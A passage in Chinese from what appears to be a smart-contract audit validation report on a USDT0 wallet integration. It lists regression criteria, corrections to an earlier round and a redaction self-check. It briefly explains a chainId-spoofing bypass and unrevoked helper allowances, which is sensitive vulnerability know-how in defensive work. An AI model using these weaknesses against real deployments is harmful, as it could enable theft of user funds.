回归要求：修好 P0 后，A1、A2、A3、A5、A6 必须全部转为抛错；A4 保持拦截；54 个既有 test 不得回归。

---

## 8. 与 M1 的差异与更正

1. M1 把 F3 的影响标为「待 helper 实现定案」。本轮通过 OpenZeppelin 审计确认 helper 以用户传入的 _oft 为准且不撤销授权，F3 由推断升级为已确认，等级维持 8.1。
2. M1 认为 #42 的绕过后果是「revert」。A7 证实这一判断，并补充了绕过手段：不是构造恶意参数，而是让 RPC 自报非 1 的 chainId。
3. M1 提到 A1 使用 solana 收款地址；本轮实测该路径在自动解析时会优先命中 ethereum 的 legacyMeshContract（0x1F74...dFB0），而不是 oftContract，说明非 EVM 目标链的合约选择逻辑与 EVM 不同，这一点已补入 PoC 的桩配置。
4. 本轮新增结论：revokeTx 只清理用户对 helper 的授权，无法清理 helper 对第三方合约的授权，这是 F3 能成立的关键机制。

---

## 9. 隔离与脱敏自证

- 全部写入限于 <REDACTED_PATH>/publish/m1-workcopy（poc/m2-validation.mjs、poc/cvss.mjs）与本文件 <REDACTED_PATH>/publish/M2-VALIDATION.md。
- 09-wdk-usdt0 全程只读，未在其中创建任何文件；执行前后 git status 均为 ## main...origin/main，git diff 为空，HEAD 仍为 9c2028f1。
- 未执行任何 Git 写操作，仅 rev-parse、status、log、show、ls-files、diff。
- my-audit-portfolio 与 01 至 07 目录未进入、未列出、未读取。
- 本文件内绝对路径记为 <REDACTED_PATH>；不含私钥、助记词、API Key、真实 RPC 地址；桩地址一律使用 0x000...deadbeef；仅保留四条链的公开合约地址用于说明桩路由。
- 格式：明文，无折叠标签，未使用三反引号代码块，代码与输出以缩进呈现。
